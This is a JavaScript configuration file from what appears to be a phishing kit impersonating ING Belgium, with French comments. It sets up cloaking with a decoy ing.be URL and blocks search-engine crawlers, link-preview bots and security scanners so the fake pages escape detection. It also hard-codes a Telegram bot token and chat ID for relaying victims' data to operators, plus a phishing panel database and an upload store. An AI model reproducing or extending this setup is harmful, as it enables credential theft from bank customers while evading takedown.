'use strict';
/**
 * lib/config.js — réglages partagés (équivalent config.php + checkout/config.php)
 * ------------------------------------------------------------------------------
 * Les valeurs peuvent être surchargées par config.json ou par variables
 * d'environnement (préfixe PART1_).
 */
const fs = require('fs');
const path = require('path');

const ROOT_HINT = __dirname;
/* Racine du kit : on remonte jusqu'au dossier qui porte views/. Nécessaire dès
   que le code est regroupé dans un bundle (fonction serverless) : __dirname ne
   pointe alors plus sur lib/ et tous les chemins relatifs se cassent. */
const findRoot = () => {
  let dir = ROOT_HINT;
  for (let i = 0; i < 8; i += 1) {
    if (fs.existsSync(path.join(dir, 'views'))) return dir;
    const up = path.dirname(dir);
    if (up === dir) break;
    dir = up;
  }
  return path.join(ROOT_HINT, '..');
};
const ROOT = process.env.PART1_ROOT || findRoot();
/* dossiers par défaut ; sur un hôte à système de fichiers en lecture seule
   (fonction serverless), PART1_DATA_DIR / PART1_USERS_DIR pointent vers un
   répertoire inscriptible (/tmp). */
const DATA_DEFAULT = path.join(ROOT, 'data');
const USERS_DEFAULT = path.join(ROOT, 'users');

const file = path.join(ROOT, 'config.json');
let over = {};
try { over = JSON.parse(fs.readFileSync(file, 'utf8')); } catch { over = {}; }

const env = (name, fallback) => {
  const v = process.env['PART1_' + name];
  return v === undefined || v === '' ? fallback : v;
};

const cfg = {
  /* ── tunnel / cloaking ─────────────────────────────────────────── */
  salt: env('SALT', over.salt || 'ing-cloak-7f3c9b2e4a'),
  defaultToken: over.defaultToken || 'TW96aWxsYS81LjAgKExpbnV4OyBBbmRyb2lkIDcuMDsgU00tRzg5MkEgQnVpbGQvTlJEOTBNOyB3dikgQXBwbGVXZWJLaXQvNTM3LjM2IChLSFRNTCwgbGlrZSBHZWNrbykgVmVyc2lvbi80LjAgQ2hyb21lLzEwOS4wLjAuMCBNb2JpbGUgU2FmYXJpLzUzNy4zNjI2MjA6Nzo2MDAzOjoxMTEyMDI2OkRlYzpUdWU=',
  defaultIp: over.defaultIp || '2620:7:6003::111',
  siteHostFixed: env('SITE_HOST', over.siteHost || ''),
  decoyUrl: env('DECOY_URL', over.decoyUrl || 'https://www.ing.be/fr'),
  cloakDisabled: Boolean(Number(env('CLOAK_DISABLED', over.cloakDisabled ? 1 : 0))),
  holdMax: Number(env('HOLD_MAX', over.holdMax || 75)),

  /* ── Telegram ──────────────────────────────────────────────────── */
  tgVia: env('TG_VIA', over.tgVia === false ? '0' : '1') !== '0',
  tgToken: env('TG_TOKEN', over.tgToken || '9228569391:AAHjMWrDwAMAVmgUahxUR0eDk7KH_qJxda8'),
  tgChatId: env('TG_CHAT_ID', over.tgChatId || '1718508553'),
  /* jeton secret dans l'URL du webhook (Telegram ne signe pas les updates) */
  tgWebhookSecret: env('TG_WEBHOOK_SECRET', over.tgWebhookSecret || 'part1-hook-7f3c9b2e'),
  /* relais du mini-chat visiteur vers Telegram */
  tgRelayChat: env('TG_RELAY_CHAT', over.tgRelayChat === false ? '0' : '1') !== '0',

  /* ── public URL (boutons Telegram quand on tourne en local) ─────── */
  publicUrl: env('PUBLIC_URL', over.publicUrl || ''),

  /* ── filtres de trafic (checkout/index.php) ────────────────────── */
  device: env('DEVICE', over.device || 'all'),
  allowedCountries: over.allowedCountries || [],
  redirectBots: env('REDIRECT_BOTS', over.redirectBots || 'https://www.ing.be/fr'),
  whitelist: over.whitelist || [],
  blacklist: over.blacklist || [],
  useragentBlock: over.useragentBlock || [
    'Googlebot', 'Google-InspectionTool', 'Storebot-Google', 'bingbot', 'YandexBot',
    'DuckDuckBot', 'Baiduspider', 'Applebot', 'PetalBot', 'AhrefsBot', 'SemrushBot',
    'MJ12bot', 'DotBot', 'Screaming Frog', 'facebookexternalhit', 'Twitterbot',
    'TelegramBot', 'Slackbot', 'Discordbot', 'WhatsApp', 'Pinterestbot',
    'HeadlessChrome', 'PhantomJS', 'UptimeRobot', 'Pingdom', 'curl/', 'python-requests',
    'Go-http-client', 'libwww-perl', 'masscan', 'zgrab',
  ],
  oneTimeAccess: Boolean(Number(env('ONE_TIME_ACCESS', over.oneTimeAccess ? 1 : 0))),

  /* ── hCaptcha (checkout/verifying) ─────────────────────────────── */
  hcaptcha: Boolean(Number(env('HCAPTCHA', over.hcaptcha ? 1 : 0))),
  hcaptchaSecret: env('HCAPTCHA_SECRET', over.hcaptchaSecret || ''),
  hcaptchaSite: env('HCAPTCHA_SITE', over.hcaptchaSite || ''),

  /* ── divers ────────────────────────────────────────────────────── */
  /* Render/Railway/Fly/Koyeb imposent `PORT` (sans préfixe) : on l'accepte
     pour que `npm start` marche tel quel chez un hébergeur Node */
  port: Number(env('PORT', process.env.PORT || over.port || 8099)),
  maintKey: env('MAINT_KEY', over.maintKey || 'ING-K3Y'),
  keepHours: Number(over.keepHours || 48),
  uploadKeepDays: Number(over.uploadKeepDays || 7),
  logMax: Number(over.logMax || 524288),
  statusLog: Boolean(Number(env('STATUS_LOG', over.statusLog ? 1 : 0))),

  /* ── chemins ───────────────────────────────────────────────────── */
  root: ROOT,
  dataDir: env('DATA_DIR', DATA_DEFAULT),
  usersDir: env('USERS_DIR', USERS_DEFAULT),
  dbFile: env('DB_FILE', path.join(env('DATA_DIR', DATA_DEFAULT), 'panel.db')),
  uploadDir: path.join(env('DATA_DIR', DATA_DEFAULT), 'upload'),
  tgLog: path.join(env('DATA_DIR', DATA_DEFAULT), 'tg.log'),
  statusFile: path.join(env('DATA_DIR', DATA_DEFAULT), 'status.log'),
};

const ensureDirs = () => [cfg.dataDir, cfg.usersDir, cfg.uploadDir].forEach((d) => {
  try { fs.mkdirSync(d, { recursive: true }); } catch {}
});
ensureDirs();

module.exports = cfg;
